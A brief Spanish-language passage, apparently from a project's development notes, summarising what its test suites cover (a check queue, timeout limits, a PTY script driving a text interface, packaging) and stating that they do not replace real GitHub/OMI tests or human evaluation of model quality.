Seguridad sin la nota. La cola de checks (`harness-check-queue`, `development-check-turn`): espera, PID muerto, edad, tope, enlaces, datos ajenos, Esc y el setup que sólo espera la primera vez. Los timeouts (`harness-check-timing`, `harness-commands`, `development-check-turn`): piso de 1,5×, también desde un setup, tope de 1800 s y la sugerencia tras un corte. El guion PTY con plazo por fase (`pty-driver`, `workspace-triage-runtime`): cada paso espera lo que pinta la TUI y una falla dice en qué fase quedó. No prueban la calibración de blocker o aviso contra un modelo real. El empaquetado comprueba el binario instalado. No equivalen a una prueba contra GitHub/OMI real ni a una evaluación de calidad de modelos: esas pruebas requieren una persona.
